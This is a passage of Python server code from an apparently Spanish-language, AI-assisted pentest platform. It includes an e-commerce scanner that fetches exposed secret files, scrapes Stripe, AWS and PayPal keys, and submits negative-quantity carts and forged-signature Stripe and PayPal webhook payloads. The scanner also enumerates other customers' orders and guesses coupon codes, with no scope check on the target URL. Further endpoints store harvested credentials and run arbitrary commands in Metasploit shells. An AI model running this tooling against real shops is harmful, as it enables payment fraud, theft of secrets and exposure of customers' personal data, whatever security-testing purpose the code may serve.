            evidence_all.append({"session_id": sess["session_id"], "evidence": ev})
            # Parse and save credentials from session evidence
            eng_file = f"auto_{body.ip.replace('.','_')}_{datetime.now().strftime('%Y%m%d_%H%M')}.md"
            ev_creds = _parse_session_evidence_creds(ev, body.ip, eng_file)
            for c in ev_creds:
                _save_cred(c)
            if ev_creds:
                yield sse({"type": "cred_found", "creds": ev_creds})
                yield sse({"type": "token", "t": f"  🔑 **{len(ev_creds)} entrada(s) guardada(s) en vault/credentials/**\n"})
            yield sse({"type": "token", "t": f"\n## Evidencia — Sesión {sess['session_id']}\n"})
            for key, val in ev.items():
                if val and key != "error":
                    yield sse({"type": "evidence", "key": key, "value": str(val)[:500]})
                    yield sse({"type": "token", "t": f"### {key}\n```\n{str(val)[:500]}\n```\n"})

        # ── Phase 6: Report ────────────────────────────────────────────────────
        yield sse({"type": "phase", "phase": "report", "msg": "Generando reporte final..."})

        actions_log = "\n".join(
            f"- [{i+1}] {t['tool']} {t.get('target','')} → {t.get('result','?')}"
            for i, t in enumerate(state["tried"])
        )
        evidence_log = ""
        for ev_entry in evidence_all:
            evidence_log += f"\n### Sesión {ev_entry['session_id']}\n"
            for k, v in ev_entry["evidence"].items():
                if v: evidence_log += f"**{k}:**\n```\n{str(v)[:400]}\n```\n"

        report_prompt = f"""Eres un pentester senior redactando un reporte ejecutivo de un engagement autorizado.

TARGET: {body.ip} | OS: {nmap_data.get('os','Desconocido')} | CONTEXTO: {body.context or 'Lab autorizado'}

SERVICIOS ENCONTRADOS:
{nmap_summary}

ACCIONES DEL AGENTE ({state['iteration']} iteraciones):
{actions_log}

HALLAZGOS:
{chr(10).join(f'- {f}' for f in state['findings']) or '- Sin hallazgos críticos'}

SESIONES OBTENIDAS: {len(sessions_found)}
{evidence_log}

Genera un reporte ejecutivo en markdown:
## Resumen Ejecutivo
## Superficie de Ataque
## Vulnerabilidades Explotadas (CVE, CVSS estimado)
## Evidencia de Acceso
## Impacto en el Negocio
## Remediación Priorizada

Técnico y profesional. Responde en español."""

        full_report = ""
        yield sse({"type": "token", "t": "\n---\n\n"})
        async for token in stream_llm(report_prompt, TASK_MODELS.get("security", model)):
            full_report += token
            yield sse({"type": "token", "t": token})

        safe_ip = body.ip.replace(".", "_")
        note = Path(VAULT_DIR) / "pentest" / f"auto_{safe_ip}_{datetime.now().strftime('%Y%m%d_%H%M')}.md"
        note.parent.mkdir(parents=True, exist_ok=True)
        note.write_text(
            f"---\ntarget: {body.ip}\nsessions: {len(sessions_found)}\n"
            f"findings: {len(state['findings'])}\niterations: {state['iteration']}\n"
            f"date: {datetime.now().isoformat()}\ntype: auto-pentest\n---\n\n{full_report}",
            encoding="utf-8",
        )
        yield sse({"type": "saved", "path": str(note.relative_to(Path(VAULT_DIR)))})
        yield sse({"type": "done"})

    return StreamingResponse(generate(), media_type="text/event-stream",
                             headers={"Cache-Control": "no-cache", "X-Accel-Buffering": "no"})


# ── E-commerce scanner ────────────────────────────────────────────────────────

def _ecom_req(url: str, method: str = "GET", data: dict = None,
              headers: dict = None, timeout: int = 10) -> tuple:
    """HTTP request helper. Returns (response, error_str)."""
    try:
        hdrs = {
            "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36",
            "Accept": "text/html,application/xhtml+xml,application/json,*/*",
        }
        if headers: hdrs.update(headers)
        if method == "POST":
            r = _req.post(url, data=data, json=data if isinstance(data, dict) else None,
                          headers=hdrs, timeout=timeout, allow_redirects=True, verify=False)
        else:
            r = _req.get(url, headers=hdrs, timeout=timeout, allow_redirects=True, verify=False)
        return r, None
    except Exception as e:
        return None, str(e)

def _detect_platform(base: str) -> dict:
    """Detect e-commerce platform and version from HTTP responses."""
    info = {"platform": "unknown", "version": "", "technologies": [], "headers": {}}
    r, err = _ecom_req(base)
    if err or not r: return info

    body   = r.text.lower()
    hdrs   = {k.lower(): v for k, v in r.headers.items()}
    info["headers"] = dict(r.headers)

    if "x-powered-by" in hdrs: info["technologies"].append(hdrs["x-powered-by"])
    if "server" in hdrs:       info["technologies"].append(hdrs["server"])

    # Platform fingerprints
    if "woocommerce" in body or "/wp-content/" in body:
        info["platform"] = "WooCommerce/WordPress"
        m = re.search(r'woocommerce[/\s]+(\d+\.\d+[\.\d]*)', body)
        if m: info["version"] = m.group(1)
    elif "magento" in body or "mage/" in body or "mage.cookies" in body:
        info["platform"] = "Magento"
    elif "shopify" in body or "cdn.shopify.com" in body:
        info["platform"] = "Shopify"
    elif "prestashop" in body or "presta" in body:
        info["platform"] = "PrestaShop"
    elif "opencart" in body or "route=common" in body:
        info["platform"] = "OpenCart"
    elif "bigcommerce" in body:
        info["platform"] = "BigCommerce"

    return info

def _check_exposed_files(base: str) -> list[dict]:
    """Check for sensitive files commonly exposed in e-commerce sites."""
    findings = []
    targets = [
        (".env",                    "critical", "Variables de entorno — credenciales DB, API keys"),
        (".env.local",              "critical", "Variables de entorno locales"),
        (".env.production",         "critical", "Variables de entorno de producción"),
        ("wp-config.php",           "critical", "Config WordPress — DB credentials"),
        ("wp-config.php.bak",       "critical", "Backup de wp-config.php"),
        ("wp-config-sample.php",    "info",     "Sample config WordPress"),
        (".git/HEAD",               "high",     "Repositorio Git expuesto — código fuente filtrado"),
        (".git/config",             "high",     "Config Git con remote URL"),
        ("dump.sql",                "critical", "Dump de base de datos"),
        ("backup.sql",              "critical", "Backup SQL"),
        ("database.sql",            "critical", "Dump de base de datos"),
        ("db.sql",                  "critical", "Dump de base de datos"),
        ("phpMyAdmin/",             "high",     "phpMyAdmin expuesto"),
        ("phpmyadmin/",             "high",     "phpMyAdmin expuesto"),
        ("pma/",                    "high",     "phpMyAdmin expuesto"),
        ("adminer.php",             "high",     "Adminer expuesto — acceso a DB"),
        ("config.php",              "high",     "Archivo de configuración expuesto"),
        ("app/etc/env.php",         "critical", "Magento env — credenciales DB"),
        ("app/etc/local.xml",       "critical", "Magento config local"),
        ("var/export/",             "high",     "Directorio de exportaciones Magento"),
        ("error_log",               "medium",   "Log de errores PHP"),
        ("php_error.log",           "medium",   "Log de errores PHP"),
        ("debug.log",               "medium",   "Log de debug"),
        ("storage/logs/laravel.log","high",     "Laravel log — stack traces"),
        ("info.php",                "medium",   "phpinfo() expuesto"),
        ("phpinfo.php",             "medium",   "phpinfo() expuesto"),
        ("test.php",                "medium",   "Archivo de test expuesto"),
        ("robots.txt",              "info",     "robots.txt — rutas internas"),
        ("sitemap.xml",             "info",     "Sitemap — estructura del sitio"),
        ("crossdomain.xml",         "medium",   "crossdomain policy"),
        (".htaccess",               "medium",   "Configuración Apache expuesta"),
        ("composer.json",           "medium",   "Dependencias expuestas"),
        ("package.json",            "medium",   "Dependencias Node expuestas"),
    ]
    for path, severity, desc in targets:
        url = f"{base.rstrip('/')}/{path}"
        r, err = _ecom_req(url, timeout=6)
        if err or not r: continue
        if r.status_code in (200, 301, 302, 403):
            body_snippet = r.text[:300] if r.status_code == 200 else ""
            has_content  = bool(body_snippet.strip())
            if r.status_code == 200 and has_content:
                findings.append({
                    "type": "exposed_file", "severity": severity,
                    "url": url, "status": r.status_code,
                    "description": desc, "snippet": body_snippet[:200],
                })
            elif r.status_code == 403 and path in (".git/HEAD", ".env", "wp-config.php"):
                findings.append({
                    "type": "exposed_file", "severity": "medium",
                    "url": url, "status": 403,
                    "description": f"{desc} (403 — puede ser bypasseable)",
                    "snippet": "",
                })
    return findings

def _check_payment_keys(base: str) -> list[dict]:
    """Scan page source for exposed payment API keys and secrets."""
    findings = []
    patterns = [
        (r'sk_live_[0-9a-zA-Z]{24,}',  "critical", "Stripe SECRET key expuesta en source"),
        (r'sk_test_[0-9a-zA-Z]{24,}',  "high",     "Stripe test secret key en source"),
        (r'pk_live_[0-9a-zA-Z]{24,}',  "medium",   "Stripe publishable key live"),
        (r'pk_test_[0-9a-zA-Z]{24,}',  "info",     "Stripe publishable key test"),
        (r'rk_live_[0-9a-zA-Z]{24,}',  "critical", "Stripe restricted key"),
        (r'whsec_[0-9a-zA-Z]{32,}',    "critical", "Stripe webhook secret expuesto"),
        (r'[A-Z0-9]{20}:[A-Za-z0-9_-]{43}', "critical", "PayPal client_secret format"),
        (r'"client_secret"\s*:\s*"[^"]{20,}"', "critical", "PayPal/OAuth client_secret"),
        (r'AKIA[0-9A-Z]{16}',          "critical", "AWS Access Key ID"),
        (r'[0-9a-zA-Z/+]{40}',         "high",     "Posible AWS Secret Key"),
        (r'SG\.[a-zA-Z0-9_-]{22}\.[a-zA-Z0-9_-]{43}', "high", "SendGrid API key"),
        (r'braintree.*?private_key.*?["\']([^"\']{32,})', "critical", "Braintree private key"),
        (r'square.*?access_token.*?["\']([^"\']{50,})', "critical", "Square access token"),
        (r'sandbox.*mode.*true',        "medium",   "Modo sandbox activo en producción"),
    ]
    urls_to_scan = [base]
    # Also try to find JS files with keys
    r, _ = _ecom_req(base)
    if r:
        js_files = re.findall(r'src=["\']([^"\']+\.js[^"\']*)["\']', r.text)
        for js in js_files[:8]:
            js_url = js if js.startswith("http") else f"{base.rstrip('/')}/{js.lstrip('/')}"
            urls_to_scan.append(js_url)

    for scan_url in urls_to_scan[:10]:
        r, err = _ecom_req(scan_url, timeout=8)
        if err or not r: continue
        for pattern, severity, desc in patterns:
            matches = re.findall(pattern, r.text, re.IGNORECASE)
            for match in matches[:3]:
                val = match if isinstance(match, str) else match[0] if match else ""
                findings.append({
                    "type": "api_key_leak", "severity": severity,
                    "url": scan_url, "description": desc,
                    "value": val[:50] + ("..." if len(val) > 50 else ""),
                })
    return findings

def _check_admin_panels(base: str) -> list[dict]:
    """Discover exposed admin panels."""
    findings = []
    panels = [
        ("/wp-admin/",           "WordPress Admin"),
        ("/wp-login.php",        "WordPress Login"),
        ("/administrator/",      "Joomla Admin"),
        ("/admin/",              "Generic Admin"),
        ("/admin/login",         "Generic Admin Login"),
        ("/backend/",            "Backend Panel"),
        ("/manager/",            "Manager Panel"),
        ("/cpanel/",             "cPanel"),
        ("/webmail/",            "Webmail"),
        ("/index.php/admin/",    "Magento Admin (default)"),
        ("/admin_area/",         "Admin Area"),
        ("/adminpanel/",         "Admin Panel"),
        ("/panel/",              "Panel"),
        ("/controlpanel/",       "Control Panel"),
        ("/moderator/",          "Moderator Panel"),
    ]
    for path, name in panels:
        url = f"{base.rstrip('/')}{path}"
        r, err = _ecom_req(url, timeout=5)
        if err or not r: continue
        if r.status_code in (200, 301, 302):
            findings.append({
                "type": "admin_panel", "severity": "high",
                "url": url, "status": r.status_code,
                "description": f"{name} accesible ({r.status_code})",
            })
    return findings

def _check_price_tampering(base: str, platform: str) -> list[dict]:
    """Test business logic: price manipulation, negative qty, cart poisoning."""
    findings = []

    # Common cart/checkout endpoints per platform
    cart_endpoints = {
        "WooCommerce/WordPress": [
            ("/?wc-ajax=add_to_cart", "POST", {"product_id": "1", "quantity": "-1"}),
            ("/?wc-ajax=add_to_cart", "POST", {"product_id": "1", "quantity": "0"}),
            ("/cart/", "POST", {"quantity": "-1"}),
        ],
        "Magento": [
            ("/checkout/cart/add/", "POST", {"qty": "-1", "product": "1"}),
            ("/checkout/cart/updatePost/", "POST", {"cart": {"1": {"qty": "-1"}}}),
        ],
        "PrestaShop": [
            ("/index.php?controller=cart", "POST", {"qty": "-1", "id_product": "1", "op": "up"}),
        ],
        "OpenCart": [
            ("/index.php?route=checkout/cart/add", "POST", {"quantity": "-1", "product_id": "1"}),
        ],
    }.get(platform, [
        ("/cart", "POST", {"quantity": "-1", "price": "0.01"}),
        ("/add-to-cart", "POST", {"qty": "-1"}),
    ])

    for endpoint, method, payload in cart_endpoints:
        url = f"{base.rstrip('/')}{endpoint}"
        r, err = _ecom_req(url, method=method, data=payload, timeout=8)
        if err or not r: continue
        body = r.text.lower()
        # Signs of success: added to cart, subtotal, no error about invalid qty
        success_signals = ["cart", "subtotal", "total", "added", "success"]
        error_signals   = ["invalid", "error", "must be", "minimum", "cannot"]
        if (any(s in body for s in success_signals) and
                not any(e in body for e in error_signals)):
            findings.append({
                "type": "business_logic", "severity": "critical",
                "url": url, "description": f"Negative quantity accepted ({method} {endpoint})",
                "request": f"{method} {url}\nBody: {payload}",
                "impact": "Atacante puede obtener crédito en cuenta o artículos gratis",
            })

    # Check if price param in URL is accepted
    test_urls = [
        f"{base}/?price=0.01", f"{base}/checkout?amount=1",
        f"{base}/cart?total=0.01",
    ]
    for url in test_urls:
        r, err = _ecom_req(url, timeout=5)
        if err or not r: continue
        if re.search(r'0\.01|amount.*0\.01|price.*0\.01', r.text, re.I):
            findings.append({
                "type": "business_logic", "severity": "critical",
                "url": url, "description": "Price reflected in page — possible GET parameter tampering",
                "request": f"GET {url}",
                "impact": "Potencial manipulación de precio vía parámetro GET",
            })

    return findings

def _check_webhooks(base: str) -> list[dict]:
    """Test payment webhook endpoints for signature bypass."""
    findings = []
    webhook_paths = [
        "/webhook", "/webhooks", "/payment/webhook", "/stripe/webhook",
        "/paypal/webhook", "/paypal/ipn", "/ipn", "/payment/ipn",
        "/payment/callback", "/payment/notify", "/payment/return",
        "/wc-api/WC_Gateway_Stripe", "/wc-api/WC_Gateway_Paypal",
        "/wc-api/woocommerce_stripe", "/?wc-api=WC_Stripe_Webhook_Handler",
        "/checkout/onepage/success/", "/module/paypal/validation",
    ]
    # Fake Stripe event payload
    fake_stripe = json.dumps({
        "id": "evt_test_h4ckos",
        "type": "payment_intent.succeeded",
        "data": {"object": {"amount": 100, "currency": "usd", "status": "succeeded",
                             "metadata": {"order_id": "9999"}}},
    })
    # Fake PayPal IPN
    fake_paypal = ("payment_status=Completed&receiver_email=test@test.com"
                   "&mc_gross=0.01&mc_currency=USD&txn_id=FAKEID123&custom=9999")

    for path in webhook_paths:
        url = f"{base.rstrip('/')}{path}"
        # Try Stripe-style
        r, err = _ecom_req(url, method="POST", data=None,
                           headers={"Content-Type": "application/json",
                                    "Stripe-Signature": "t=1234567890,v1=fakesig"},
                           timeout=6)
        if not err and r and r.status_code not in (404, 405, 410):
            note = ""
            if r.status_code == 200:
                # If 200 with fake sig → likely NOT verifying signature
                note = " ⚠ 200 OK con firma FALSA — posible bypass de verificación"
            findings.append({
                "type": "webhook", "severity": "critical" if r.status_code == 200 else "high",
                "url": url, "status": r.status_code,
                "description": f"Webhook endpoint encontrado{note}",
                "request": f"POST {url}\nStripe-Signature: t=1234567890,v1=fakesig\n{fake_stripe[:200]}",
                "impact": "Si no verifica firma: atacante puede confirmar órdenes sin pagar",
            })

        # Try PayPal IPN-style
        r2, err2 = _ecom_req(url, method="POST", data=fake_paypal,
                              headers={"Content-Type": "application/x-www-form-urlencoded"},
                              timeout=6)
        if not err2 and r2 and r2.status_code == 200 and path not in [f[2] for f in findings]:
            findings.append({
                "type": "webhook", "severity": "high",
                "url": url, "status": r2.status_code,
                "description": "Posible PayPal IPN endpoint — responde 200 a payload falso",
                "request": f"POST {url}\n{fake_paypal[:200]}",
                "impact": "Verificar si procesa órdenes sin validar origen con PayPal",
            })
    return findings

def _check_idor_orders(base: str) -> list[dict]:
    """Test for IDOR in order/invoice endpoints."""
    findings = []
    idor_paths = [
        "/order/{id}", "/orders/{id}", "/account/order/{id}",
        "/my-account/view-order/{id}", "/invoice/{id}",
        "/checkout/order-received/{id}/", "/index.php?controller=order-detail&id_order={id}",
        "/index.php?route=account/order/info&order_id={id}",
        "/customer/order/view/order_id/{id}/",
    ]
    for path in idor_paths:
        for test_id in ["1", "2", "100", "1000"]:
            url = f"{base.rstrip('/')}{path.replace('{id}', test_id)}"
            r, err = _ecom_req(url, timeout=5)
            if err or not r: continue
            if r.status_code == 200:
                body = r.text.lower()
                # Signs of order data: email, address, product names
                data_signals = ["email", "@", "address", "billing", "shipping",
                                "order", "total", "item", "product"]
                if sum(1 for s in data_signals if s in body) >= 3:
                    findings.append({
                        "type": "idor", "severity": "high",
                        "url": url, "status": 200,
                        "description": f"IDOR potencial — /order/{test_id} devuelve datos sin autenticación",
                        "request": f"GET {url}",
                        "impact": "Acceso a datos de pedidos de otros clientes (PII leak)",
                    })
    return findings

def _check_coupons(base: str, platform: str) -> list[dict]:
    """Test coupon abuse: brute force, negative discount, stacking."""
    findings = []
    coupon_endpoints = {
        "WooCommerce/WordPress": "/?wc-ajax=apply_coupon",
        "Magento": "/coupon/couponPost/",
        "PrestaShop": "/index.php?controller=cart",
        "OpenCart": "/index.php?route=checkout/cart/coupon",
    }.get(platform, "/coupon")

    url = f"{base.rstrip('/')}{coupon_endpoints}"
    # Test predictable coupon codes
    test_codes = ["ADMIN", "TEST", "WELCOME", "DISCOUNT10", "SALE", "2024", "2025",
                  "FREE", "PROMO", "1234", "OFF10", "SAVE20"]
    valid_codes = []
    for code in test_codes:
        payload = {"coupon_code": code, "security": "", "coupon": code}
        r, err = _ecom_req(url, method="POST", data=payload, timeout=5)
        if err or not r: continue
        body = r.text.lower()
        if any(s in body for s in ["coupon applied", "discount", "success", "valid"]):
            valid_codes.append(code)

    if valid_codes:
        findings.append({
            "type": "coupon_abuse", "severity": "medium",
            "url": url, "description": f"Códigos de cupón predecibles encontrados: {valid_codes}",
            "request": f"POST {url}\ncoupon_code={valid_codes[0]}",
            "impact": "Descuentos no autorizados — pérdida de ingresos",
        })
    else:
        # Check for lack of rate limiting
        payloads_sent = 0
        for _ in range(10):
            r, err = _ecom_req(url, method="POST", data={"coupon_code": "AAAA"}, timeout=3)
            if err: break
            payloads_sent += 1
        if payloads_sent >= 10:
            findings.append({
                "type": "coupon_abuse", "severity": "medium",
                "url": url, "description": "Sin rate limiting en endpoint de cupones",
                "request": f"POST {url} (10 requests en < 5s — sin bloqueo)",
                "impact": "Brute force de códigos de cupón viable",
            })
    return findings


class EcomScanRequest(BaseModel):
    url: str
    platform_hint: str = ""  # override auto-detect
    model: str = DEFAULT_MODEL

@app.post("/api/ecommerce-scan")
async def ecommerce_scan(body: EcomScanRequest):
    base = body.url.rstrip("/")
    if not base.startswith("http"):
        base = "https://" + base
    model = body.model

    async def generate():
        loop = asyncio.get_running_loop()
        all_findings: list[dict] = []

        # ── Plataforma ────────────────────────────────────────────────────────
        yield sse({"type": "phase", "phase": "recon", "msg": "Detectando plataforma..."})
        platform_info = await loop.run_in_executor(_executor, lambda: _detect_platform(base))
        platform = body.platform_hint or platform_info["platform"]
        yield sse({"type": "token", "t": f"## E-commerce Security Scan\n**Target:** {base}\n"
                                          f"**Plataforma:** {platform}\n"
                                          f"**Tecnologías:** {', '.join(platform_info['technologies'][:4]) or 'N/D'}\n\n"})

        # ── Archivos expuestos ─────────────────────────────────────────────────
        yield sse({"type": "phase", "phase": "files", "msg": "Buscando archivos sensibles..."})
        exposed = await loop.run_in_executor(_executor, lambda: _check_exposed_files(base))
        all_findings.extend(exposed)
        if exposed:
            yield sse({"type": "token", "t": f"### Archivos/Rutas Expuestos ({len(exposed)})\n"})
            for f in exposed:
                sev_icon = {"critical":"🔴","high":"🟠","medium":"🟡","info":"🔵"}.get(f["severity"],"⚪")
                yield sse({"type": "finding", "finding": f})
                yield sse({"type": "token", "t": f"{sev_icon} `{f['url']}` [{f['status']}] — {f['description']}\n"
                                                  + (f"  ```\n  {f['snippet'][:150]}\n  ```\n" if f.get('snippet') else "")})

        # ── API Keys en source ─────────────────────────────────────────────────
        yield sse({"type": "phase", "phase": "keys", "msg": "Escaneando source por API keys..."})
        keys = await loop.run_in_executor(_executor, lambda: _check_payment_keys(base))
        all_findings.extend(keys)
        if keys:
            yield sse({"type": "token", "t": f"\n### API Keys / Secrets en Source ({len(keys)})\n"})
            for f in keys:
                sev_icon = {"critical":"🔴","high":"🟠","medium":"🟡","info":"🔵"}.get(f["severity"],"⚪")
                yield sse({"type": "finding", "finding": f})
                yield sse({"type": "token", "t": f"{sev_icon} **{f['description']}**\n  Valor: `{f['value']}`\n  URL: {f['url']}\n"})

        # ── Admin panels ───────────────────────────────────────────────────────
        yield sse({"type": "phase", "phase": "admin", "msg": "Buscando paneles de administración..."})
        admins = await loop.run_in_executor(_executor, lambda: _check_admin_panels(base))
        all_findings.extend(admins)
        if admins:
            yield sse({"type": "token", "t": f"\n### Paneles de Admin ({len(admins)})\n"})
            for f in admins:
                yield sse({"type": "finding", "finding": f})
                yield sse({"type": "token", "t": f"🟠 `{f['url']}` — {f['description']}\n"})

        # ── Business Logic ─────────────────────────────────────────────────────
        yield sse({"type": "phase", "phase": "logic", "msg": "Probando business logic (price/qty tampering)..."})
        logic = await loop.run_in_executor(_executor, lambda: _check_price_tampering(base, platform))
        all_findings.extend(logic)
        if logic:
            yield sse({"type": "token", "t": f"\n### Business Logic Flaws ({len(logic)})\n"})
            for f in logic:
                yield sse({"type": "finding", "finding": f})
                yield sse({"type": "token", "t": f"🔴 **{f['description']}**\n  Impact: {f.get('impact','')}\n"
                                                  f"  Request:\n  ```\n  {f.get('request','')[:200]}\n  ```\n"})

        # ── Webhooks ──────────────────────────────────────────────────────────
        yield sse({"type": "phase", "phase": "webhooks", "msg": "Probando webhook endpoints..."})
        webhooks = await loop.run_in_executor(_executor, lambda: _check_webhooks(base))
        all_findings.extend(webhooks)
        if webhooks:
            yield sse({"type": "token", "t": f"\n### Webhooks de Pago ({len(webhooks)})\n"})
            for f in webhooks:
                sev_icon = {"critical":"🔴","high":"🟠"}.get(f["severity"],"🟡")
                yield sse({"type": "finding", "finding": f})
                yield sse({"type": "token", "t": f"{sev_icon} `{f['url']}` [{f['status']}] — {f['description']}\n"
                                                  f"  Impact: {f.get('impact','')}\n"})

        # ── IDOR ──────────────────────────────────────────────────────────────
        yield sse({"type": "phase", "phase": "idor", "msg": "Probando IDOR en órdenes..."})
        idor = await loop.run_in_executor(_executor, lambda: _check_idor_orders(base))
        all_findings.extend(idor)
        if idor:
            yield sse({"type": "token", "t": f"\n### IDOR en Órdenes ({len(idor)})\n"})
            for f in idor:
                yield sse({"type": "finding", "finding": f})
                yield sse({"type": "token", "t": f"🟠 `{f['url']}` — {f['description']}\n"
                                                  f"  Impact: {f.get('impact','')}\n"})

        # ── Coupons ───────────────────────────────────────────────────────────
        yield sse({"type": "phase", "phase": "coupons", "msg": "Probando abuso de cupones..."})
        coupons = await loop.run_in_executor(_executor, lambda: _check_coupons(base, platform))
        all_findings.extend(coupons)
        if coupons:
            yield sse({"type": "token", "t": f"\n### Coupon Abuse ({len(coupons)})\n"})
            for f in coupons:
                yield sse({"type": "finding", "finding": f})
                yield sse({"type": "token", "t": f"🟡 **{f['description']}**\n  Impact: {f.get('impact','')}\n"})

        # ── AI analysis + report ───────────────────────────────────────────────
        yield sse({"type": "phase", "phase": "report", "msg": "IA generando análisis y remediaciones..."})

        sev_order  = {"critical": 0, "high": 1, "medium": 2, "low": 3, "info": 4}
        sorted_f   = sorted(all_findings, key=lambda x: sev_order.get(x.get("severity","info"), 5))
        findings_text = "\n".join(
            f"[{f.get('severity','?').upper()}] {f.get('type','?')}: {f.get('description','')} — {f.get('url','')}"
            for f in sorted_f[:30]
        )
        counts = {}
        for f in all_findings:
            s = f.get("severity","info")
            counts[s] = counts.get(s, 0) + 1

        prompt = f"""Eres un penetration tester senior especializado en e-commerce y seguridad de pagos.

TARGET: {base}
PLATAFORMA: {platform}
HALLAZGOS AUTOMATIZADOS ({len(all_findings)} total):
{findings_text or 'Sin hallazgos automáticos — análisis manual requerido'}

Conteo: {counts}

Genera un reporte ejecutivo completo en markdown:

## Resumen Ejecutivo
Riesgo general (Critical/High/Medium/Low), principales vulnerabilidades, impacto económico estimado.

## Hallazgos Críticos y Altos
Para cada uno: descripción técnica, request HTTP exacto para reproducirlo, impacto en el negocio (pérdida $ estimada), CVSS v3.1, remediación específica con código si aplica.

## Business Logic — Vectores No Testeados Automáticamente
Lista de pruebas manuales que el pentester debe ejecutar:
- Race conditions en pagos (herramienta: Turbo Intruder / Burp)
- Currency confusion attacks
- Free shipping threshold bypass
- Account takeover en checkout
- Replay de transacciones

## CVEs Relevantes para {platform}
Los CVEs más críticos conocidos para esta plataforma en los últimos 2 años.

## Plan de Remediación Priorizado
Tabla: Hallazgo | Prioridad | Esfuerzo | Responsable sugerido | Plazo

Responde en español. Sé técnico y específico."""

        full_report = ""
        yield sse({"type": "token", "t": "\n---\n\n"})
        async for token in stream_llm(prompt, TASK_MODELS.get("ecom", model)):
            full_report += token
            yield sse({"type": "token", "t": token})

        # Save to vault
        safe = re.sub(r'[^\w]', '_', base.replace("https://","").replace("http://",""))[:40]
        note = Path(VAULT_DIR) / "pentest" / f"ecom_{safe}_{datetime.now().strftime('%Y%m%d_%H%M')}.md"
        note.parent.mkdir(parents=True, exist_ok=True)
        note.write_text(
            f"---\ntarget: {base}\nplatform: {platform}\nfindings: {len(all_findings)}\n"
            f"date: {datetime.now().isoformat()}\ntype: ecom-scan\n---\n\n{full_report}",
            encoding="utf-8",
        )
        yield sse({"type": "saved", "path": str(note.relative_to(Path(VAULT_DIR)))})
        yield sse({"type": "done", "total_findings": len(all_findings), "counts": counts})

    return StreamingResponse(generate(), media_type="text/event-stream",
                             headers={"Cache-Control": "no-cache", "X-Accel-Buffering": "no"})

# ── Credentials API ───────────────────────────────────────────────────────────

@app.get("/api/credentials")
async def list_credentials(ip: str = "", service: str = "", type_: str = ""):
    creds = _load_creds()
    if ip:      creds = [c for c in creds if c.get("ip","").startswith(ip)]
    if service: creds = [c for c in creds if service.lower() in (c.get("service","") or "").lower()]
    if type_:   creds = [c for c in creds if c.get("type","") == type_]
    return {"credentials": sorted(creds, key=lambda x: x.get("date",""), reverse=True), "total": len(creds)}

class CredInput(BaseModel):
    ip: str
    service: str = ""
    port: int | None = None
    username: str = ""
    password: str = ""
    hash: str = ""
    notes: str = ""

@app.post("/api/credentials")
async def add_credential(body: CredInput):
    entry = {
        "ip": body.ip, "port": body.port, "service": body.service,
        "username": body.username, "password": body.password or None,
        "hash": body.hash or None, "type": "manual",
        "method": "manual", "verified": True,
        "date": datetime.now().isoformat(), "engagement": body.notes,
    }
    _save_cred(entry)
    return {"ok": True}

@app.delete("/api/credentials/{cred_id}")
async def delete_credential(cred_id: str):
    creds = _load_creds()
    before = len(creds)
    creds = [c for c in creds if c.get("id") != cred_id]
    _creds_index_path().write_text(json.dumps(creds, ensure_ascii=False, indent=2), encoding="utf-8")
    return {"ok": True, "removed": before - len(creds)}

@app.get("/api/credentials/stats")
async def cred_stats():
    creds = _load_creds()
    by_type    = {}
    by_service = {}
    by_ip      = {}
    for c in creds:
        by_type[c.get("type","?")] = by_type.get(c.get("type","?"), 0) + 1
        svc = c.get("service", "?")
        by_service[svc] = by_service.get(svc, 0) + 1
        ip = c.get("ip","?")
        by_ip[ip] = by_ip.get(ip, 0) + 1
    return {"total": len(creds), "by_type": by_type, "by_service": by_service, "by_ip": by_ip}

# ── LHOST auto-detect ─────────────────────────────────────────────────────────
@app.get("/api/lhost")
async def detect_lhost():
    import socket
    for fn in [
        lambda: socket.gethostbyname("host.docker.internal"),
        lambda: (lambda s: (s.connect(("8.8.8.8", 80)), s.getsockname()[0], s.close()) and None)(socket.socket(socket.AF_INET, socket.SOCK_DGRAM)),
    ]:
        try:
            ip = fn()
            if ip and isinstance(ip, str): return {"lhost": ip}
        except: pass
    return {"lhost": LHOST or ""}

# ── Scope endpoints ────────────────────────────────────────────────────────────
@app.get("/api/scope")
async def get_scope():
    return _load_scope()

class ScopeInput(BaseModel):
    ranges: list[str]
    notes: str = ""

@app.post("/api/scope")
async def set_scope(body: ScopeInput):
    _scope_file.write_text(json.dumps({"ranges": body.ranges, "notes": body.notes}, indent=2))
    return {"ok": True}

# ── MSF Sessions ──────────────────────────────────────────────────────────────
@app.get("/api/msf-sessions")
async def list_msf_sessions():
    loop = asyncio.get_running_loop()
    def get():
        try:
            c = _msf_client()
            return {"sessions": c.sessions.list, "connected": True}
        except Exception as e:
            return {"sessions": {}, "connected": False, "error": str(e)}
    return await loop.run_in_executor(_executor, get)

class SessionExec(BaseModel):
    command: str

@app.post("/api/msf-sessions/{sid}/exec")
async def exec_in_session(sid: str, body: SessionExec):
    import time as _time

    async def generate():
        def run():
            try:
                c     = _msf_client()
                shell = c.sessions.session(sid)
                shell.write(f"{body.command}\n")
                _time.sleep(2)
                return shell.read() or "(sin output)"
            except Exception as e:
                return f"Error: {e}"
        loop   = asyncio.get_running_loop()
        output = await loop.run_in_executor(_executor, run)
        yield sse({"type": "output", "output": output})
        yield sse({"type": "done"})

    return StreamingResponse(generate(), media_type="text/event-stream",
                             headers={"Cache-Control": "no-cache", "X-Accel-Buffering": "no"})

# ── Engagements history ───────────────────────────────────────────────────────
@app.get("/api/engagements")
async def list_engagements():
    pentest_dir = Path(VAULT_DIR) / "pentest"
    if not pentest_dir.exists():
        return {"engagements": []}
    result = []
    for f in sorted(pentest_dir.glob("auto_*.md"), key=lambda x: x.stat().st_mtime, reverse=True):
        content = f.read_text(encoding="utf-8", errors="ignore")
        meta: dict = {}
        if content.startswith("---"):
            end = content.find("---", 3)
            if end > 0:
                for line in content[3:end].strip().split("\n"):
                    if ":" in line:
                        k, v = line.split(":", 1)
                        meta[k.strip()] = v.strip()
        result.append({
            "filename": f.name,
            "target": meta.get("target", "?"),
            "sessions": int(meta.get("sessions", 0)),
            "findings": int(meta.get("findings", 0)),
            "iterations": int(meta.get("iterations", 0)),
            "date": meta.get("date", ""),
        })
    return {"engagements": result}

@app.get("/api/engagements/{filename}")
async def get_engagement(filename: str):
    name = Path(filename).name
    if not name.startswith("auto_"):
        raise HTTPException(404)
    p = Path(VAULT_DIR) / "pentest" / name
    if not p.exists():
        raise HTTPException(404)
    return {"content": p.read_text(encoding="utf-8", errors="ignore")}

# ── PDF export ────────────────────────────────────────────────────────────────
class PdfInput(BaseModel):
    content: str
    title: str = "Reporte de Penetración"

@app.post("/api/report/pdf")
